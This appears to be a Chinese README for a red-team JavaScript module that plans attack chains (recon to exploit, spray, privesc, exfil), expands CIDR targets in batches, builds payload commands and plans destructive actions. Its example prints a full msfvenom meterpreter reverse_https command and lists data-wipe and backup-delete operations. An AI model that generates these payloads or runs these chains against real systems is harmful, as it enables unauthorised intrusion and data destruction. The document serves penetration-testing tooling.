# 攻击链 · 规划、编排与批量目标

> 版本：`v1.1.92-wxcvm.53` · 对应 [七层计划](MASTER_PLAN_7LAYER.zh-CN.md) 的 Phase 4.1 / M4.1.1、M4.1.2、M4.1.5

## 这是什么

```
画像 ──► planChain ──► 阶段序列 + 降级分支
                            │
                    runChain（注入执行器）
                            ▼
                       轨迹 / 证据 / 状态
CIDR ──► planMassTargets ──► 目标清单 + 批次
```

全部纯逻辑：不发起请求、不扫描、不写库。

## 规划

```js
import { planChain } from './lib/redteam/attack-chain/index.js'

planChain({ profile: { os: 'linux', exposure: 'external', goal: 'foothold' } })
// stages: recon → scan → assess → exploit → spray-sensitive → cleanup
// branches: exploit 失败 → fallback:spray-sensitive
```

画像字段与效果：

| 字段 | 取值 | 影响 |
|---|---|---|
| `exposure` | `external` / `internal` | 外部无凭据时补 recon；内部直接进 scan |
| `credentials` | bool | 有凭据时跳过 recon 与 spray |
| `services` | string[] | 非空时确保包含 scan |
| `goal` | `foothold` / `domain` / `data` | 决定 privesc/lateral/exfil 是否入链 |

每个阶段带 `requires` / `produces` / `onFailure`（`stop` / `continue` / `fallback:<stage>`）。

## 编排

```js
const result = await runChain({
  plan,
  dryRun: false,
  executors: {
    recon: async ({ stage, evidence }) => ({ status: 'success', evidence: { asset_id: 1 } }),
    scan: async () => ({ status: 'failed', error: 'timeout' }),
  },
})
```

- **默认 `dryRun: true`**：不调用执行器，轨迹全部 `planned`；
- 缺失执行器 → `unsupported`，不计成功；
- 执行器返回非法 `status` → 按 `failed` 处理；
- 失败按 `onFailure`：`stop` 中断、`continue` 继续、`fallback:x` 最多回溯 2 次；
- 成功阶段的 `evidence` 合并进上下文，供后续阶段使用；
- 总状态：`planned` / `success`（无失败）/ `partial`（有成功也有失败）/ `failed`。

## 批量

```js
planMassTargets({ cidr: '10.0.0.0/28', ports: [80, 443], concurrency: 4,
                  exclude: ['10.0.0.2', '10.0.0.8/31'] })
```

- IPv4 only；prefix 0–32；`/31`、`/32` 不剔除首尾；
- `/30` 及更小范围剔除网络与广播地址；
- `maxHosts` 1–4096，超出截断并置 `summary.truncated`；
- 端口 1–65535、去重、最多 100 个；
- `exclude` 支持单 IP 与 CIDR；
- 批次按 `concurrency`（1–64）切分。

## 载荷工厂

```js
planPayload({ os: 'windows', arch: 'x64', lhost: '10.0.0.1', lport: 8443 })
// msfvenom -p windows/x64/meterpreter/reverse_https LHOST=10.0.0.1 LPORT=8443 -f exe -o [OUTPUT]

formatShellcode([0x41, 0x42], { format: 'c' })   // "\x41\x42"
```

- 10 种载荷（windows/linux/php/java/python），`kind`: reverse / web / stager；
- `encoder` 取 4 种之一，`iterations` 0–30（非零时自动 `-i`）；
- 只生成命令，不执行 `msfvenom`。

## 破坏性操作

```js
planDestructive({ actions: ['data-wipe', 'service-stop'], target: 'host-01' })
// dryRun 默认 true → status: 'planned'
planDestructive({ dryRun: false, confirm: true, actions: ['service-stop'] })
// status: 'approved-not-executed'（仍不执行）
assessImpact({ actions: ['data-wipe', 'backup-delete'] })   // level: critical
```

5 类操作：`data-wipe` / `backup-delete` / `service-stop` / `account-disable` / `config-corrupt`，
各自带 `impact`、`reversible`、`requires` 与不可逆提示。

## 提权路径

```js
planPrivesc({ platform: 'linux', facts: { suid: true, kernelVersion: '5.4.0-1' } })
// candidates（按 risk 排序）+ unverified（未提供事实的路径）
```

Linux：SUID / sudo NOPASSWD / capabilities / 可写 cron / 可写 systemd unit / 内核版本；
Windows：Token 权限 / 服务权限 / UAC 级别。每条带 `check`（操作者自行执行的命令）与 `exploitHint`。
`observed` 只是调用方断言，不代表已复核。

## 边界

- 只读规划与编排：没有任何网络调用；
- 执行器由调用方注入，执行内容与授权范围由调用方负责；
- `unsupported` / `skipped` / `planned` 都不计入成功；
- CIDR 展开是数学枚举，不代表主机存活。

## 测试

```sh
node --test test/attack-chain.test.mjs
```

11 个用例：外部/内部画像、data 目标分支与 include、干运行、轨迹与证据合并、缺执行器、降级路径、非法返回、CIDR 展开与截断、排除与分批、输入校验。
